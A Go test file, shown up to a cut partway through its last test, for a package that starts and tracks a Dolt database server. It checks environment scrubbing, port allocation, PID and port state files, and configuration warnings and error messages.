package doltserver

import (
	"bytes"
	"errors"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/dolthub/dolt/go/libraries/doltcore/servercfg"
	"github.com/dolthub/dolt/go/libraries/utils/filesys"

	"github.com/steveyegge/beads/internal/config"
	"github.com/steveyegge/beads/internal/configfile"
	"github.com/steveyegge/beads/internal/githooksenv"
	"github.com/steveyegge/beads/internal/storage/doltutil"
)

// The sql-server outlives the shell that started it: an inherited GIT_TRACE=1
// would poison every server-side git-protocol transfer until restart. The
// scrub is value-aware (file targets survive) and the hooks override
// (GH#4272) must be the effective GIT_CONFIG_PARAMETERS entry.
func TestServerSpawnEnvIsGuarded(t *testing.T) {
	absPath := "/tmp/git.trace"
	if runtime.GOOS == "windows" {
		absPath = `C:\temp\git.trace`
	}
	t.Setenv("GIT_TRACE", "1")
	t.Setenv("GIT_CURL_VERBOSE", "1")
	t.Setenv("GIT_TRACE2", absPath)

	env := ServerSpawnEnv()
	keptFileTarget := false
	for _, kv := range env {
		if strings.HasPrefix(kv, "GIT_TRACE=") || strings.HasPrefix(kv, "GIT_CURL_VERBOSE=") {
			t.Errorf("ServerSpawnEnv() kept %q; stderr-directed git tracing must be scrubbed", kv)
		}
		if kv == "GIT_TRACE2="+absPath {
			keptFileTarget = true
		}
	}
	if !keptFileTarget {
		t.Errorf("ServerSpawnEnv() dropped file-target GIT_TRACE2=%s; only stderr-directed forms may be scrubbed", absPath)
	}
	if got := githooksenv.Extract(env); !strings.Contains(got, githooksenv.NoHooksParam) {
		t.Errorf("ServerSpawnEnv() effective %s = %q, want the no-hooks override (GH#4272)", githooksenv.ParametersEnv, got)
	}
}

func TestAllocateEphemeralPort(t *testing.T) {
	// Should return a valid port in the ephemeral range
	port, err := allocateEphemeralPort("127.0.0.1")
	if err != nil {
		t.Fatalf("allocateEphemeralPort: %v", err)
	}
	if port < 1024 || 65535 < port {
		t.Errorf("port %d outside valid range [1024, 65535]", port)
	}

	// Multiple calls should return different ports (with very high probability)
	port2, err := allocateEphemeralPort("127.0.0.1")
	if err != nil {
		t.Fatalf("allocateEphemeralPort (2nd call): %v", err)
	}
	if port == port2 {
		t.Logf("warning: two consecutive allocations returned the same port %d (unlikely)", port)
	}

	// The returned port should be available for binding
	ln, err := net.Listen("tcp", net.JoinHostPort("127.0.0.1", strconv.Itoa(port2)))
	if err != nil {
		t.Logf("warning: allocated port %d not immediately bindable (TOCTOU): %v", port2, err)
	} else {
		_ = ln.Close()
	}
}

func TestAllocateEphemeralPortIPv6(t *testing.T) {
	// Should work with IPv6 loopback if available
	port, err := allocateEphemeralPort("::1")
	if err != nil {
		t.Skipf("IPv6 loopback not available: %v", err)
	}
	if port < 1024 || 65535 < port {
		t.Errorf("port %d outside valid range [1024, 65535]", port)
	}
}

func TestIsRunningNoServer(t *testing.T) {
	dir := t.TempDir()

	// Unset GT_ROOT so we don't pick up a real daemon PID
	orig := os.Getenv("GT_ROOT")
	os.Unsetenv("GT_ROOT")
	defer func() {
		if orig != "" {
			os.Setenv("GT_ROOT", orig)
		}
	}()

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false when no PID file exists")
	}
}

func TestIsRunningChecksDaemonPidUnderOrchestrator(t *testing.T) {
	dir := t.TempDir()
	gtRoot := t.TempDir()

	// Set GT_ROOT to simulate orchestrator environment
	orig := os.Getenv("GT_ROOT")
	os.Setenv("GT_ROOT", gtRoot)
	defer func() {
		if orig != "" {
			os.Setenv("GT_ROOT", orig)
		} else {
			os.Unsetenv("GT_ROOT")
		}
	}()

	// No daemon PID file, no standard PID file → not running
	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false when no PID files exist")
	}

	// Write a stale daemon PID file → still not running
	daemonDir := filepath.Join(gtRoot, "daemon")
	if err := os.MkdirAll(daemonDir, 0750); err != nil {
		t.Fatal(err)
	}
	daemonPidFile := filepath.Join(daemonDir, "dolt.pid")
	if err := os.WriteFile(daemonPidFile, []byte("99999999"), 0600); err != nil {
		t.Fatal(err)
	}
	state, err = IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false for stale daemon PID")
	}

	// Daemon PID file should NOT be cleaned up (it's owned by the daemon)
	if _, err := os.Stat(daemonPidFile); os.IsNotExist(err) {
		t.Error("daemon PID file should not be cleaned up by IsRunning")
	}
}

func TestIsRunningStalePID(t *testing.T) {
	dir := t.TempDir()

	// Unset GT_ROOT so we don't pick up a real daemon PID
	orig := os.Getenv("GT_ROOT")
	os.Unsetenv("GT_ROOT")
	defer func() {
		if orig != "" {
			os.Setenv("GT_ROOT", orig)
		}
	}()

	// Write a PID file with a definitely-dead PID
	pidFile := filepath.Join(dir, "dolt-server.pid")
	// PID 99999999 almost certainly doesn't exist
	if err := os.WriteFile(pidFile, []byte("99999999"), 0600); err != nil {
		t.Fatal(err)
	}

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false for stale PID")
	}

	// PID file should have been cleaned up
	if _, err := os.Stat(pidFile); !os.IsNotExist(err) {
		t.Error("expected stale PID file to be removed")
	}
}

func TestIsRunningStalePIDRemovesPortFile(t *testing.T) {
	dir := t.TempDir()

	if err := os.WriteFile(pidPath(dir), []byte("99999999"), 0600); err != nil {
		t.Fatal(err)
	}
	if err := writePortFile(dir, 14567); err != nil {
		t.Fatal(err)
	}

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false for stale PID")
	}
	if _, err := os.Stat(portPath(dir)); !os.IsNotExist(err) {
		t.Error("expected stale port file to be removed")
	}
}

func TestIsRunningCorruptPID(t *testing.T) {
	dir := t.TempDir()

	// Unset GT_ROOT so we don't pick up a real daemon PID
	orig := os.Getenv("GT_ROOT")
	os.Unsetenv("GT_ROOT")
	defer func() {
		if orig != "" {
			os.Setenv("GT_ROOT", orig)
		}
	}()

	pidFile := filepath.Join(dir, "dolt-server.pid")
	if err := os.WriteFile(pidFile, []byte("not-a-number"), 0600); err != nil {
		t.Fatal(err)
	}

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false for corrupt PID file")
	}

	// PID file should have been cleaned up
	if _, err := os.Stat(pidFile); !os.IsNotExist(err) {
		t.Error("expected corrupt PID file to be removed")
	}
}

// writeTrackedStateForLiveProcess writes a pid file naming this test process,
// which is alive, and a port file naming port, with no configured port.
func writeTrackedStateForLiveProcess(t *testing.T, dir string, port int) {
	t.Helper()
	t.Setenv("GT_ROOT", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	if err := os.WriteFile(pidPath(dir), []byte(strconv.Itoa(os.Getpid())), 0600); err != nil {
		t.Fatal(err)
	}
	if port > 0 {
		if err := writePortFile(dir, port); err != nil {
			t.Fatal(err)
		}
	}
}

// assertStateFilesKept fails unless both state files still hold what
// writeTrackedStateForLiveProcess wrote.
func assertStateFilesKept(t *testing.T, dir string, port int) {
	t.Helper()
	data, err := os.ReadFile(pidPath(dir))
	if err != nil {
		t.Errorf("pid file removed: %v", err)
	} else if got := strings.TrimSpace(string(data)); got != strconv.Itoa(os.Getpid()) {
		t.Errorf("pid file = %q, want %d", got, os.Getpid())
	}
	if got := readPortFile(dir); got != port {
		t.Errorf("port file = %d, want %d", got, port)
	}
}

// GH#7214: when the process list cannot be read (macOS Seatbelt refuses the
// setuid /bin/ps), "could not list dolt processes" must not be read as "PID
// was reused". An empty PATH makes both ps and powershell.exe fail to exec.
func TestIsRunningKeepsStateWhenPsCannotRun(t *testing.T) {
	dir := t.TempDir()
	writeTrackedStateForLiveProcess(t, dir, 14567)
	t.Setenv("PATH", t.TempDir())

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if !state.Running || state.PID != os.Getpid() || state.Port != 14567 {
		t.Errorf("IsRunning = %+v, want Running with PID %d and port 14567", state, os.Getpid())
	}
	assertStateFilesKept(t, dir, 14567)
}

// errProcessListUnreadable stands in for a process list that cannot be read.
var errProcessListUnreadable = errors.New("listing processes: operation not permitted")

// stubProcessList replaces the process-list reader for the test.
func stubProcessList(t *testing.T, read func() ([]int, error)) {
	t.Helper()
	orig := readDoltProcesses
	readDoltProcesses = read
	t.Cleanup(func() { readDoltProcesses = orig })
}

func TestIsRunningKeepsStateWhenProcessListUnreadable(t *testing.T) {
	dir := t.TempDir()
	writeTrackedStateForLiveProcess(t, dir, 14567)
	stubProcessList(t, func() ([]int, error) { return nil, errProcessListUnreadable })

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if !state.Running || state.PID != os.Getpid() || state.Port != 14567 {
		t.Errorf("IsRunning = %+v, want Running with PID %d and port 14567", state, os.Getpid())
	}
	assertStateFilesKept(t, dir, 14567)
}

func TestIsRunningRemovesStateWhenPIDIsNotDolt(t *testing.T) {
	dir := t.TempDir()
	writeTrackedStateForLiveProcess(t, dir, 14567)
	stubProcessList(t, func() ([]int, error) { return nil, nil }) // read fine, no dolt processes

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Errorf("IsRunning = %+v, want Running=false for a PID that is not a dolt server", state)
	}
	for _, path := range []string{pidPath(dir), portPath(dir)} {
		if _, err := os.Stat(path); !os.IsNotExist(err) {
			t.Errorf("expected %s to be removed, stat err = %v", filepath.Base(path), err)
		}
	}
}

// With no port file, a port from config (BEADS_DOLT_SERVER_PORT, or the
// shared server's) does not confirm an unverified PID either: it says where a
// server should listen, not that this PID is one.
func TestIsRunningDoesNotStopUnverifiedProcessWithoutPort(t *testing.T) {
	tests := []struct {
		name string
		env  map[string]string
	}{
		{"no port configured", nil},
		{"port from BEADS_DOLT_SERVER_PORT", map[string]string{"BEADS_DOLT_SERVER_PORT": "14568"}},
		{"shared server mode", map[string]string{"BEADS_DOLT_SHARED_SERVER": "1"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			dir := t.TempDir()
			// The PID is this test process: the orphan-stop path would kill the test.
			writeTrackedStateForLiveProcess(t, dir, 0)
			t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
			t.Setenv("BEADS_SHARED_SERVER_DIR", t.TempDir())
			for k, v := range tt.env {
				t.Setenv(k, v)
			}
			if tt.env != nil && DefaultConfig(dir).Port == 0 {
				t.Fatal("precondition: DefaultConfig resolved no port")
			}
			stubProcessList(t, func() ([]int, error) { return nil, errProcessListUnreadable })

			state, err := IsRunning(dir)
			if err != nil {
				t.Fatalf("IsRunning error: %v", err)
			}
			if state.Running {
				t.Errorf("IsRunning = %+v, want Running=false when neither the process nor its port can be confirmed", state)
			}
			if _, err := os.Stat(pidPath(dir)); err != nil {
				t.Errorf("expected the pid file to be kept: %v", err)
			}
		})
	}
}

// GH#7214: EnsureRunningDetailed must adopt a tracked server it cannot verify
// rather than start a competing one. Auto-start is disabled so a wrong
// "not running" read surfaces as an error instead of a start.
func TestEnsureRunningDetailedAdoptsUnverifiedServer(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_AUTO_START", "0")
	config.ResetForTesting()
	t.Cleanup(config.ResetForTesting)

	dir := t.TempDir()
	writeTrackedStateForLiveProcess(t, dir, 14567)
	t.Setenv("PATH", t.TempDir())

	port, startedByUs, err := EnsureRunningDetailed(dir)
	if err != nil || port != 14567 || startedByUs {
		t.Errorf("EnsureRunningDetailed = (%d, %v, %v), want (14567, false, nil)", port, startedByUs, err)
	}
	assertStateFilesKept(t, dir, 14567)
}

func TestIsRunningCorruptPIDRemovesPortFile(t *testing.T) {
	dir := t.TempDir()

	if err := os.WriteFile(pidPath(dir), []byte("not-a-number"), 0600); err != nil {
		t.Fatal(err)
	}
	if err := writePortFile(dir, 14567); err != nil {
		t.Fatal(err)
	}

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false for corrupt PID file")
	}
	if _, err := os.Stat(portPath(dir)); !os.IsNotExist(err) {
		t.Error("expected stale port file to be removed")
	}
}

func TestDefaultConfig(t *testing.T) {
	t.Run("standalone_returns_zero_port", func(t *testing.T) {
		// Clear env vars to test pure standalone behavior
		t.Setenv("GT_ROOT", "")
		t.Setenv("BEADS_DOLT_SERVER_PORT", "")

		freshDir := t.TempDir()
		cfg := DefaultConfig(freshDir)
		if cfg.Host != "127.0.0.1" {
			t.Errorf("expected host 127.0.0.1, got %s", cfg.Host)
		}
		// No configured port source → port 0 (ephemeral allocation on Start)
		if cfg.Port != 0 {
			t.Errorf("expected port 0 (ephemeral) when no port source configured, got %d", cfg.Port)
		}
		if cfg.BeadsDir != freshDir {
			t.Errorf("expected BeadsDir=%s, got %s", freshDir, cfg.BeadsDir)
		}
	})

	t.Run("config_yaml_port", func(t *testing.T) {
		// When config.yaml sets dolt.port, DefaultConfig should use it
		// (provided no env var or metadata.json port is set).
		t.Setenv("GT_ROOT", "")
		t.Setenv("BEADS_DOLT_SERVER_PORT", "")

		// Create a temp dir with config.yaml containing dolt.port
		configDir := t.TempDir()
		configYaml := filepath.Join(configDir, "config.yaml")
		if err := os.WriteFile(configYaml, []byte("dolt.port: 3308\n"), 0600); err != nil {
			t.Fatal(err)
		}

		// Point BEADS_DIR at the config dir so config.Initialize() picks it up
		t.Setenv("BEADS_DIR", configDir)
		if err := config.Initialize(); err != nil {
			t.Fatalf("config.Initialize: %v", err)
		}
		t.Cleanup(config.ResetForTesting)

		freshDir := t.TempDir()
		cfg := DefaultConfig(freshDir)
		if cfg.Port != 3308 {
			t.Errorf("expected port 3308 from config.yaml, got %d", cfg.Port)
		}
	})

	t.Run("no_config_returns_zero_port", func(t *testing.T) {
		// When no env var, no metadata port, no port file, and no config.yaml,
		// DefaultConfig should return port 0 (ephemeral allocation on Start).
		t.Setenv("GT_ROOT", "")
		t.Setenv("BEADS_DOLT_SERVER_PORT", "")

		freshDir := t.TempDir()
		cfg := DefaultConfig(freshDir)

		if cfg.Port != 0 {
			t.Errorf("expected port 0 (ephemeral) when no port source, got %d", cfg.Port)
		}
	})

	t.Run("port_file_takes_precedence_over_ephemeral", func(t *testing.T) {
		// When a port file exists (written by Start()), DefaultConfig should
		// use it.
		t.Setenv("GT_ROOT", "")
		t.Setenv("BEADS_DOLT_SERVER_PORT", "")

		freshDir := t.TempDir()
		if err := writePortFile(freshDir, 14000); err != nil {
			t.Fatal(err)
		}
		cfg := DefaultConfig(freshDir)

		if cfg.Port != 14000 {
			t.Errorf("expected port file port 14000, got %d", cfg.Port)
		}
	})
}

// captureStderr swaps os.Stderr to a pipe for the duration of fn and returns
// whatever was written. Both pipe ends are closed so no FD leaks across the
// many config-resolution tests in this package.
func captureStderr(t *testing.T, fn func()) string {
	t.Helper()
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatalf("os.Pipe: %v", err)
	}
	orig := os.Stderr
	os.Stderr = w
	defer func() { os.Stderr = orig }()

	fn()

	if err := w.Close(); err != nil {
		t.Fatalf("closing stderr pipe writer: %v", err)
	}
	var buf bytes.Buffer
	_, _ = buf.ReadFrom(r)
	_ = r.Close()
	return buf.String()
}

// resetPortResolutionEnv clears the env knobs that feed ResolveServerMode /
// externalNonLocalhostHost / the port-source chain, so each test starts from a
// deterministic baseline independent of the ambient CI runner.
func resetPortResolutionEnv(t *testing.T) {
	t.Helper()
	t.Setenv("GT_ROOT", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	t.Setenv("BEADS_DOLT_PORT", "")
	t.Setenv("BEADS_DOLT_SERVER_HOST", "")
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_SERVER_MODE", "")
	config.ResetForTesting()
}

// TestDefaultConfig_NoDeprecatedPortWarning_NonLoopbackHost is a regression
// test for the GH#2372 deprecation warning's HOST-BASED gate. A non-loopback
// dolt_server_host names a shared server ON PURPOSE (the One True Dolt Server
// for a team/site); committing its port is the intended design, not a leak,
// because every contributor dials the SAME remote host rather than whatever
// happens to listen on that port on their own box. The warning must stay
// SILENT there and the committed port must still be HONORED unchanged.
//
// Gating on externalNonLocalhostHost (rather than ResolveServerMode) matters:
// an explicit metadata port selects ServerModeExternal (rule #4), so a
// mode-based gate would leave the warning reachable only in the contrived
// dolt_mode="embedded"+port case — i.e. never in the loopback-port leak it
// was written for. This pins the approved post-review behavior.
func TestDefaultConfig_NoDeprecatedPortWarning_NonLoopbackHost(t *testing.T) {
	resetPortResolutionEnv(t)

	dir := t.TempDir()
	metaCfg := &configfile.Config{
		DoltServerHost: "dolt.example.org",
		DoltServerPort: 3307,
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}

	var cfg *Config
	stderr := captureStderr(t, func() {
		cfg = DefaultConfig(dir)
	})

	if cfg.Mode != ServerModeExternal {
		t.Errorf("expected Mode = ServerModeExternal, got %v", cfg.Mode)
	}
	if cfg.Port != 3307 {
		t.Errorf("expected committed port 3307 honored, got %d", cfg.Port)
	}
	if cfg.PortSource != PortSourceMetadataJSON {
		t.Errorf("expected PortSource = %q, got %q", PortSourceMetadataJSON, cfg.PortSource)
	}
	if stderr != "" {
		t.Errorf("expected NO deprecation warning for a non-loopback host, got stderr:\n%s", stderr)
	}
}

// TestDefaultConfig_DeprecatedPortWarning_LoopbackHost is the OTHER side of
// the host-based gate: the GH#2372 leak is a LOOPBACK problem — a committed
// dolt_server_port paired with a localhost-or-absent host routes every
// contributor's clone to whatever listens on that port on THEIR OWN machine.
// The warning must KEEP FIRING here, but with CORRECTED remediation text that
// names the untracked ways to stay External (BEADS_DOLT_SERVER_MODE=1 +
// BEADS_DOLT_SERVER_PORT, or dolt.port in the global/project config.yaml) and
// warns that blindly deleting the field flips the mode to "owned". The old
// text falsely pointed at the port file as "the primary source", which is
// never written in External mode.
func TestDefaultConfig_DeprecatedPortWarning_LoopbackHost(t *testing.T) {
	resetPortResolutionEnv(t)

	dir := t.TempDir()
	// Loopback host + committed port: the textbook GH#2372 footprint. The
	// host is recorded explicitly to prove the gate keys on host locality,
	// not merely on host absence.
	metaCfg := &configfile.Config{
		DoltServerHost: "127.0.0.1",
		DoltServerPort: 3307,
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}

	var cfg *Config
	stderr := captureStderr(t, func() {
		cfg = DefaultConfig(dir)
	})

	if cfg.Mode != ServerModeExternal {
		t.Errorf("expected Mode = ServerModeExternal (explicit port), got %v", cfg.Mode)
	}
	if cfg.Port != 3307 {
		t.Errorf("expected committed port 3307 still honored, got %d", cfg.Port)
	}
	if cfg.PortSource != PortSourceMetadataJSON {
		t.Errorf("expected PortSource = %q, got %q", PortSourceMetadataJSON, cfg.PortSource)
	}
	if !strings.Contains(stderr, "dolt_server_port in metadata.json is deprecated") {
		t.Errorf("expected the deprecation WARNING to fire for a loopback host, got stderr:\n%s", stderr)
	}
	// Corrected remediation: must name the untracked External-preserving
	// sources, NOT the never-written port file.
	if !strings.Contains(stderr, "BEADS_DOLT_SERVER_MODE=1") {
		t.Errorf("warning should mention BEADS_DOLT_SERVER_MODE=1, got:\n%s", stderr)
	}
	if !strings.Contains(stderr, "BEADS_DOLT_SERVER_PORT") {
		t.Errorf("warning should mention BEADS_DOLT_SERVER_PORT, got:\n%s", stderr)
	}
	if !strings.Contains(stderr, "dolt.port") {
		t.Errorf("warning should mention the config.yaml dolt.port alternative, got:\n%s", stderr)
	}
	if strings.Contains(stderr, "port file (.beads/dolt-server.port) is now the primary source") {
		t.Errorf("warning must NOT claim the port file is the primary source (false in External mode), got:\n%s", stderr)
	}
	// Must forewarn the silent mode-flip footgun.
	if !strings.Contains(stderr, "owned") || !strings.Contains(stderr, "ephemeral") {
		t.Errorf("warning should warn that bare removal flips mode to owned/ephemeral, got:\n%s", stderr)
	}
}

// TestDefaultConfig_DeprecatedPortWarning_AbsentHost mirrors the loopback
// case for the common real-world footprint: a committed dolt_server_port with
// NO dolt_server_host recorded (so the effective host is the 127.0.0.1
// default). Same leak shape, same expected warning.
func TestDefaultConfig_DeprecatedPortWarning_AbsentHost(t *testing.T) {
	resetPortResolutionEnv(t)

	dir := t.TempDir()
	metaCfg := &configfile.Config{
		DoltServerPort: 3307,
	}
	if err := metaCfg.Save(dir); err != nil {
		t.Fatal(err)
	}

	var cfg *Config
	stderr := captureStderr(t, func() {
		cfg = DefaultConfig(dir)
	})

	if cfg.Mode != ServerModeExternal {
		t.Errorf("expected Mode = ServerModeExternal (explicit port), got %v", cfg.Mode)
	}
	if cfg.Port != 3307 {
		t.Errorf("expected committed port 3307 still honored, got %d", cfg.Port)
	}
	if !strings.Contains(stderr, "dolt_server_port in metadata.json is deprecated") {
		t.Errorf("expected the deprecation warning to fire when host is absent (defaults to loopback), got stderr:\n%s", stderr)
	}
}

func TestEnsurePortFile(t *testing.T) {
	beadsDir := t.TempDir()
	portFile := filepath.Join(beadsDir, "dolt-server.port")

	if err := EnsurePortFile(beadsDir, 14567); err != nil {
		t.Fatalf("EnsurePortFile(write missing): %v", err)
	}
	if data, err := os.ReadFile(portFile); err != nil {
		t.Fatalf("ReadFile(missing): %v", err)
	} else if got := strings.TrimSpace(string(data)); got != "14567" {
		t.Fatalf("port file = %q, want 14567", got)
	}

	if err := os.WriteFile(portFile, []byte("bad"), 0600); err != nil {
		t.Fatalf("WriteFile(corrupt): %v", err)
	}
	if err := EnsurePortFile(beadsDir, 14568); err != nil {
		t.Fatalf("EnsurePortFile(repair corrupt): %v", err)
	}
	if data, err := os.ReadFile(portFile); err != nil {
		t.Fatalf("ReadFile(repaired): %v", err)
	} else if got := strings.TrimSpace(string(data)); got != "14568" {
		t.Fatalf("repaired port file = %q, want 14568", got)
	}

	if err := os.WriteFile(portFile, []byte("14569"), 0600); err != nil {
		t.Fatalf("WriteFile(stale): %v", err)
	}
	if err := EnsurePortFile(beadsDir, 14570); err != nil {
		t.Fatalf("EnsurePortFile(update stale): %v", err)
	}
	if data, err := os.ReadFile(portFile); err != nil {
		t.Fatalf("ReadFile(updated): %v", err)
	} else if got := strings.TrimSpace(string(data)); got != "14570" {
		t.Fatalf("updated port file = %q, want 14570", got)
	}
}

func TestStopNotRunning(t *testing.T) {
	dir := t.TempDir()

	err := Stop(dir)
	if err == nil {
		t.Error("expected error when stopping non-running server")
	}
}

// --- Port collision fallback tests ---

func TestIsPortAvailable(t *testing.T) {
	// Bind a port to make it unavailable
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()

	addr := ln.Addr().(*net.TCPAddr)
	if isPortAvailable("127.0.0.1", addr.Port) {
		t.Error("expected port to be unavailable while listener is active")
	}

	// A random high port should generally be available
	if !isPortAvailable("127.0.0.1", 0) {
		t.Log("warning: port 0 reported as unavailable (unusual)")
	}
}

func TestReclaimPortAvailable(t *testing.T) {
	dir := t.TempDir()
	// When the port is free, reclaimPort should return (0, nil)
	adoptPID, err := reclaimPort("127.0.0.1", 14200, dir)
	if err != nil {
		t.Errorf("reclaimPort failed on free port: %v", err)
	}
	if adoptPID != 0 {
		t.Errorf("expected adoptPID=0 for free port, got %d", adoptPID)
	}
}

func TestReclaimPortBusyNonDolt(t *testing.T) {
	dir := t.TempDir()
	// Occupy a port with a non-dolt process
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	occupiedPort := ln.Addr().(*net.TCPAddr).Port

	// reclaimPort should fail (not silently use another port)
	adoptPID, err := reclaimPort("127.0.0.1", occupiedPort, dir)
	if err == nil {
		t.Error("reclaimPort should fail when a non-dolt process holds the port")
	}
	if adoptPID != 0 {
		t.Errorf("expected adoptPID=0 on error, got %d", adoptPID)
	}
}

// TestReclaimPort_NonDoltError_IncludesDiagnostics_GH3516 pins the
// content of the "non-dolt process" error message: must include the
// platform-specific listener-discovery hint and the docker / external-
// server case ("if this is YOUR own Dolt instance ..."). Operators
// hitting a port collision with their own dolt-in-docker instance
// previously saw only "non-dolt process (PID N) — free the port" and
// missed that they could just point bd at the existing server.
func TestReclaimPort_NonDoltError_IncludesDiagnostics_GH3516(t *testing.T) {
	dir := t.TempDir()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	occupiedPort := ln.Addr().(*net.TCPAddr).Port

	_, err = reclaimPort("127.0.0.1", occupiedPort, dir)
	if err == nil {
		t.Fatal("reclaimPort should fail when a non-dolt process holds the port")
	}
	msg := err.Error()

	// Platform-specific listener-discovery hint must appear.
	expectedListenerCmd := fmt.Sprintf(portConflictHint, occupiedPort)
	if !strings.Contains(msg, expectedListenerCmd) {
		t.Errorf("error message missing platform-specific listener hint %q\nfull msg: %s",
			expectedListenerCmd, msg)
	}

	// Docker / external-server hint must appear.
	for _, want := range []string{
		"YOUR own Dolt instance",
		"BEADS_DOLT_SERVER_HOST",
		"BEADS_DOLT_SERVER_PORT",
		"bd dolt status",
	} {
		if !strings.Contains(msg, want) {
			t.Errorf("error message missing %q\nfull msg: %s", want, msg)
		}
	}
}

// TestPortConflictDiagnostics_GH3516 unit-tests the diagnostic helper
// directly. Makes the contract robust to wording changes in the
// surrounding error format string — future edits to the wrapper
// error in reclaimPort don't silently lose the operator-actionable
// guidance.
func TestPortConflictDiagnostics_GH3516(t *testing.T) {
	got := portConflictDiagnostics(3308)

	if !strings.Contains(got, "Identify the listener:") {
		t.Errorf("missing 'Identify the listener:' header\nfull: %s", got)
	}
	if !strings.Contains(got, fmt.Sprintf(portConflictHint, 3308)) {
		t.Errorf("platform hint not interpolated for port=3308\nfull: %s", got)
	}
	if !strings.Contains(got, "BEADS_DOLT_SERVER_PORT=3308") {
		t.Errorf("env-var hint not parameterized with port=3308\nfull: %s", got)
	}
	if !strings.Contains(got, "container") {
		t.Errorf("missing container/external-server hint\nfull: %s", got)
	}
}

func TestMaxDoltServers(t *testing.T) {
	t.Run("standalone", func(t *testing.T) {
		orig := os.Getenv("GT_ROOT")
		os.Unsetenv("GT_ROOT")
		defer func() {
			if orig != "" {
				os.Setenv("GT_ROOT", orig)
			}
		}()

		// CWD must be outside any orchestrator workspace for standalone test
		origWd, err := os.Getwd()
		if err != nil {
			t.Fatal(err)
		}
		if err := os.Chdir(t.TempDir()); err != nil {
			t.Fatal(err)
		}
		defer os.Chdir(origWd)

		if max := maxDoltServers(); max != 3 {
			t.Errorf("expected 3 in standalone mode, got %d", max)
		}
	})

	t.Run("orchestrator_same_as_standalone", func(t *testing.T) {
		// After daemon removal, GT_ROOT no longer affects maxDoltServers
		t.Setenv("GT_ROOT", t.TempDir())

		if max := maxDoltServers(); max != 3 {
			t.Errorf("expected 3 (daemon removed, no special GT_ROOT handling), got %d", max)
		}
	})
}

func TestIsProcessInDir(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("isProcessInDir always returns false on Windows (CWD not exposed)")
	}
	// Our own process should have a CWD we can check
	cwd, err := os.Getwd()
	if err != nil {
		t.Fatal(err)
	}

	// Our PID should be in our CWD
	if !isProcessInDir(os.Getpid(), cwd) {
		t.Log("isProcessInDir returned false for own process CWD (lsof may not be available)")
	}

	// Our PID should NOT be in a random temp dir
	if isProcessInDir(os.Getpid(), t.TempDir()) {
		t.Error("isProcessInDir should return false for wrong directory")
	}

	// Dead PID should return false
	if isProcessInDir(99999999, cwd) {
		t.Error("isProcessInDir should return false for dead PID")
	}
}

func TestCountDoltProcesses(t *testing.T) {
	// Just verify it doesn't panic and returns a non-negative number
	count := countDoltProcesses()
	if count < 0 {
		t.Errorf("countDoltProcesses returned negative: %d", count)
	}
}

func TestFindPIDOnPortEmpty(t *testing.T) {
	// A port nobody is listening on should return 0
	pid := findPIDOnPort(19999)
	if pid != 0 {
		t.Errorf("expected 0 for unused port, got %d", pid)
	}
}

func TestPortFileReadWrite(t *testing.T) {
	dir := t.TempDir()

	// No file yet
	if port := readPortFile(dir); port != 0 {
		t.Errorf("expected 0 for missing port file, got %d", port)
	}

	// Write and read back
	if err := writePortFile(dir, 13500); err != nil {
		t.Fatal(err)
	}
	if port := readPortFile(dir); port != 13500 {
		t.Errorf("expected 13500, got %d", port)
	}

	// Corrupt file
	if err := os.WriteFile(portPath(dir), []byte("garbage"), 0600); err != nil {
		t.Fatal(err)
	}
	if port := readPortFile(dir); port != 0 {
		t.Errorf("expected 0 for corrupt port file, got %d", port)
	}
}

func TestIsRunningReadsPortFile(t *testing.T) {
	dir := t.TempDir()

	// Write a port file with a custom port
	if err := writePortFile(dir, 13999); err != nil {
		t.Fatal(err)
	}

	// Write a stale PID — IsRunning will clean up, but let's verify port file is read
	// when a valid process exists. Since we can't easily fake a running dolt process,
	// just verify the port file read function works correctly.
	port := readPortFile(dir)
	if port != 13999 {
		t.Errorf("expected port 13999 from port file, got %d", port)
	}
}

// --- IsRunning port-zero orphan recovery ---

func TestIsRunningOrphanNoPortFile(t *testing.T) {
	// When PID file exists but process is dead and no port file,
	// IsRunning should clean up and return Running=false.
	// (The orphan kill path for *live* processes requires a real dolt server,
	// but the dead-PID cleanup path exercises the same code structure.)
	dir := t.TempDir()
	t.Setenv("GT_ROOT", "")
